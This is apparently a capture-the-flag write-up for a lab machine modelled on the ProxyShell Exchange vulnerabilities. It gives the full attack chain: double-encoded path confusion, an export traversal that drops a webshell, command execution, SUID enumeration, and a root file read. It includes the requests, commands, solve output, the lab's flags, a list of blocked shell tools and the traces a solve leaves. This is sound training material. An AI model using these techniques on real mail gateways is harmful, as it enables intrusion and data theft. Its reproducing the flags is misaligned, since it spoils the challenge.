# Courier (User + Root)

**Category:** Machines · **Difficulty:** Hard · **Author:** fr1d4y · **Modelled on:** ProxyShell (CVE-2021-34473, CVE-2021-31207)

> Ironbark Corp gives staff webmail through Hermes, an in-house gateway that sits in front of the real mail system. Only the operator account is supposed to manage it. After a phishing scare, Ironbark wants the gateway tested from the outside.

Port **8000**: gateway, gauge (`/hmi/code.png`), dashboard API (`/api/hmi`), flags (`/flag/user`, `/flag/root`). The brief says an `operator` account exists with the site password scheme `mail-op-<session code>`. User and Root are separate labs.

## Bug chain
| # | Bug | Real-world analogue |
|---|---|---|
| 1 | The proxy checks access on the raw path but routes on the double-decoded path: `/mail/..%252fadmin/config` reaches `/admin/config` | ProxyShell **CVE-2021-34473** (front-end path confusion) |
| 2 | Export writes to an unsanitised destination: `{"dest":"../../www/s.py"}` drops a webshell in the web root | ProxyShell **CVE-2021-31207** (mailbox export → webshell) |
| 3 | SUID `mail-admin --template <path>` reads any file as root | Generic SUID path traversal (CWE-22) |

## Step by step
**User**
1. Read the code off `http://T:8000/hmi/code.png`; log in: `POST /login {"user":"operator","password":"mail-op-<code>"}` (sets `sid`).
2. `GET /api/hmi` lists the API: proxy, restricted admin backend, export (needs `X-Export-Key` from the admin config).
3. `GET /proxy?path=/admin/config` → 403. `GET /proxy?path=/mail/..%252fadmin/config` → `{"export_key":"XPORT-<code>"}`.
4. `POST /api/export` with `X-Export-Key` and `{"dest":"../../www/s.py"}` → "served as a handler: GET /shell?cmd=".
5. `GET /shell?cmd=cat /home/operator/user.txt` (or `/flag/user`).

**Root** (fresh Root lab: redo 1–4)
6. `GET /shell?cmd=find / -perm -4000` → `/usr/local/bin/mail-admin`; `cat /etc/cron.daily/healthcheck` shows it takes `--template <path>`.
7. `GET /shell?cmd=/usr/local/bin/mail-admin --template ../../root/root.txt` (or `/flag/root`).

## One-command PoC (while connected to the lab VPN)
```
python3 solve.py https://<instance>.euN.ctf.bracken.sh --code NNNN
```
Tested runs:
```
[*] target 10.13.4.10
[*] Step 1: login
[+] Logged in
[*] Step 2: path confusion → admin config
[+] Export key: XPORT-8409
[*] Step 3: export path traversal → webshell
[+] Webshell planted
[*] Step 4: RCE → user flag
[+] user.txt: OVERPASS{local_ironbark_mail_user_2cc9ed}
[*] Step 5: find SUID binaries
    /usr/local/bin/mail-admin
[*] Step 7: SUID path traversal → root flag
[+] root.txt: wrong instance: this is the USER lab. Start the Root challenge's own instance and repeat the chain there to get your root.txt flag.

[*] Retrieving flags via API
    user: {'flag': 'OVERPASS{local_ironbark_mail_user_2cc9ed}'}
    root: {'flag': "wrong instance: this is the USER lab. Start the Root challenge's own instance and repeat the chain there to get your root.txt flag."}
[+] flag: OVERPASS{local_ironbark_mail_user_2cc9ed}
```
```
[*] target 10.13.5.10
[*] Step 1: login
[+] Logged in
[*] Step 2: path confusion → admin config
[+] Export key: XPORT-7588
[*] Step 3: export path traversal → webshell
[+] Webshell planted
[*] Step 4: RCE → user flag
[+] user.txt: wrong instance: this is the ROOT lab. Your user.txt flag comes from the User challenge's instance.
[*] Step 5: find SUID binaries
    /usr/local/bin/mail-admin
[*] Step 7: SUID path traversal → root flag
[+] root.txt: OVERPASS{local_ironbark_mail_root_845f73}

[*] Retrieving flags via API
    user: {'flag': "wrong instance: this is the ROOT lab. Your user.txt flag comes from the User challenge's instance."}
    root: {'flag': 'OVERPASS{local_ironbark_mail_root_845f73}'}
[+] flag: OVERPASS{local_ironbark_mail_root_845f73}
```

## Catches
- `%2f` is filtered; it has to be the double-encoded `%252f`.
- The export only counts with `..` and a `.py` destination.
- The webshell is a restricted shell (`curl`, `wget`, `nc`, `bash`, `sh` blocked).

## What a solve leaves
`%252f` in `/proxy` requests, `/api/export` with a traversal destination, `/shell?cmd=` commands including `find -perm -4000` and `mail-admin --template`.
